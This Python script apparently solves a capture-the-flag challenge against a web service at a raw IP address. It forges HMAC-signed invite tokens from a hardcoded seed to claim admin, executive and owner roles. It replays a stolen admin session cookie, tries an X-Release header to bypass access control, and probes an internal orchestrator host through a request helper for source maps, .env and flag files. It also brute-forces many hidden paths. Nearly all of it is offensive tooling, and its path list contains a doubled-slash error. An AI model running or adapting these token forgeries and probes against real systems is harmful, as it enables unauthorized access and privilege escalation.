import sys,time,json,hashlib,hmac,base64,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
OP=token("operator")
PART="renderer-preview-seed"; SEED="c33cf4a323e5043fd359e84015fa9fa3"; REL="continuum-2026.12-ga"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def make_invite(payload):
    secret=hashlib.sha256(f"{PART}:{REL}:{SEED}".encode()).hexdigest()
    c=json.dumps(payload,separators=(",",":"),sort_keys=True)
    mac=hmac.new(secret.encode(), c.encode(), hashlib.sha256).hexdigest()
    return b64u(c.encode())+"."+mac
def post_invite(tok, cookie=None):
    hdr={"Content-Type":"application/json"}
    if cookie: hdr["Cookie"]="ct_session="+cookie
    req=urllib.request.Request(B+"/api/invite/accept", data=json.dumps({"token":tok}).encode(), headers=hdr)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")
    except Exception as e: return -1, str(e)[:120]
print("== A. invite pairs WITH admin cookie ==", flush=True)
now=int(time.time())
pairs=[("admin","decisions"),("admin","room"),("admin","boardroom"),("admin","executive"),("executive","decisions"),("board","decisions"),("admin","*"),("admin","all"),("admin","full"),("ceo","backoffice"),("owner","backoffice"),("admin","backoffice-admin"),("admin","backoffice:decisions"),("admin","backoffice-room"),("decider","decisions"),("admin","rooms"),("admin","flags")]
for role,scope in pairs:
    tok=make_invite({"email":"agent72@example.com","role":role,"scope":scope,"exp":now+3600})
    st,b=post_invite(tok, ADMIN)
    print(f"  {role}/{scope} -> {st} {b[:110]}", flush=True)
    time.sleep(0.5)
print("== B. X-Release header on room paths (admin cookie) ==", flush=True)
def eget(path, extra=None):
    hdr={"Cookie":"ct_session="+ADMIN}
    if extra: hdr.update(extra)
    req=urllib.request.Request(B+path, headers=hdr)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
for rel in ["continuum-2026.12-ga","internal","continuum-2026.12-preview"]:
    for p in ["/room","/decisions","/backoffice","/admin","/flag","/"]:
        st,body=eget(p, {"X-Release":rel})
        if st!=404 and st!=-1:
            print("  XREL",rel,p,st,len(body),body[:80],flush=True)
        time.sleep(0.45)
print("== C. orchestrator assets guesses ==", flush=True)
names=["app.js","index.js","main.js","edge.js.map","backoffice.js.map","room.js.map","decisions.js.map","renderer.js.map","invite.js.map","server.js.map","orchestrator.js.map","config.js.map","room.json","decisions.json","rooms.json","state.json","flag.txt","flag","notes.txt","README.md",".env","config.py","app.py","internal-app.js","app.js.map.bak","room.js","decisions.js"]
for n in names:
    st,b=probe("http://orchestrator:9000/assets/"+n, OP)
    if '"status":404' not in b and "404 Not Found" not in b:
        print("  ASSET HIT",n,st,b[:200],flush=True)
    time.sleep(0.45)
print("== D. extra thematic paths on edge ==", flush=True)
extra=["/room-where-it-happens","/where-it-happens-room","/theroomwhereithappens","/room-where-the-real-decisions-happen","/ivory-tower","/penthouse","/executive-suite","/suite","/throne-room","/crown-room","/classified","/restricted","/top-secret","/topsecret","/members-only","/members","/trustees-room","/stewards-room","/owners-box","/owners-suite","/principals-office","/partners-room","/founders-room","/command-bunker","/war-cabinet","/cabinet-room","/executive-briefing","/briefing-center","/situation-center","/decision-center","/decision-hall","/decision-suite","/board-suite","/governance","/oversight","/authority","/mandate","/directive","/directives","/policy","/policies","/strategy","/agenda","/minutes","/verdict","/ruling","/decree","/order-room","/orders","/ring","/circle","/inner-circle","/elite","/privileged","/chosen","/select","/citadel","/keep","/tower","/control-center","/operations-center","/ops-center","/soc-center"]
for w in extra:
    for p in ["/"+w, "/api/"+w]:
        st,body=eget(p)
        if st!=404 and b"404 Not Found" not in body and st!=-1:
            print("  EDGE HIT",st,p,len(body),body[:150],flush=True)
        time.sleep(0.45)
print("DONE")
